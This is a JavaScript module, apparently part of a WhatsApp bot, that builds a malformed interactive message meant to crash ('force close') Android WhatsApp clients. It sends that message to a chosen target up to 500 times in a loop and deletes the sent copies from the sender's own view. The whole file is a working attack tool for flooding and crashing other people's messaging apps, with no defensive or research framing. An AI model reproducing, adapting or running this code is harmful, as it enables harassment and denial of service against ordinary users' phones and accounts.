const memoryGuard = require('../utils/memoryGuard');
const {
  sleep,
  markFloodMsgId,
  isSocketOpen,
  waitForSocketBackpressure,
  reclaimServerMemoryIfNeeded,
  createSequentialDeleteForMeQueue
} = require('../utils/floodGuard');

function buildAndroidFcPayload() {
  const actions = {
    text: "Aliw - Executed¿!",
  };

  return {
    interactiveMessage: {
      body: {
        text: "Aliw - Executed¿!",
      },
      nativeFlowMessage: {
        buttons: [
          {
            name: "single_select",
            buttonParamsJson: JSON.stringify({
              icon: "DEFAULT",
              action_selected: actions,
            }),
          },
          {
            name: "call_permission_request",
            buttonParamsJson: JSON.stringify({
              icon: "DEFAULT",
              action_selected: actions,
            }),
          },
        ],
      },
    },
  };
}

async function fcNanasNoClick(sock, target, countOverride) {
  const parsedCount = parseInt(String(countOverride || ''), 10);
  const LOOP = (Number.isFinite(parsedCount) && parsedCount > 0)
    ? Math.min(parsedCount, 500)
    : 500;

  const payload = buildAndroidFcPayload();

  console.log(`[fcNanasNoClick] Start - target: ${target} (${LOOP}x)`);

  let success = 0;
  let fail = 0;
  let consecutiveFails = 0;
  const deleteQueue = typeof sock?.chatModify === 'function'
    ? createSequentialDeleteForMeQueue(sock, target, { delayMs: 400, maxQueue: 600 })
    : null;

  for (let i = 0; i < LOOP; i++) {
    if (!isSocketOpen(sock)) {
      fail++;
      break;
    }
    const attempt = i + 1;

    try {
      await waitForSocketBackpressure(sock, 256 * 1024);

      const t0 = Date.now();

      const msgId = await Promise.race([
        sock.relayMessage(target, payload, {
          noSelfSync: true,
        }),
        new Promise((_, rej) => setTimeout(() => rej(new Error('Relay timeout (10s)')), 10000))
      ]);

      if (typeof msgId === 'string' && msgId) {
        markFloodMsgId(msgId);
        if (globalThis.messageLogs && typeof globalThis.messageLogs === 'object') {
          delete globalThis.messageLogs[msgId];
        }
        if (deleteQueue) {
          deleteQueue.enqueue(msgId, Math.floor(Date.now() / 1000));
        }
      }

      success++;
      consecutiveFails = 0;
      console.log(
        `[OK] ${attempt}/${LOOP} - ${target} (${Date.now() - t0}ms) (S: ${success} | F: ${fail})`
      );
    } catch (e) {
      fail++;
      consecutiveFails++;
      const errMsg = String(e?.message || e || 'Relay failed');
      console.log(
        `[FAIL] ${attempt}/${LOOP} - ${target}: ${errMsg} (S: ${success} | F: ${fail})`
      );
      if (/connection closed|not open|logged out|stream errored/i.test(errMsg) || consecutiveFails >= 5) {
        break;
      }
    }

    if ((i + 1) % 15 === 0) {
      await reclaimServerMemoryIfNeeded(memoryGuard, [], 220, 300);
    }
    if (i + 1 < LOOP) await sleep(30);
  }

  if (deleteQueue) {
    await deleteQueue.flushShort(1500);
  }

  console.log(
    `[fcNanasNoClick] DONE - Success: ${success} | Fail: ${fail} → ${target}`
  );
  return { success, fail, total: LOOP };
}

module.exports = { fcNanasNoClick, buildAndroidFcPayload };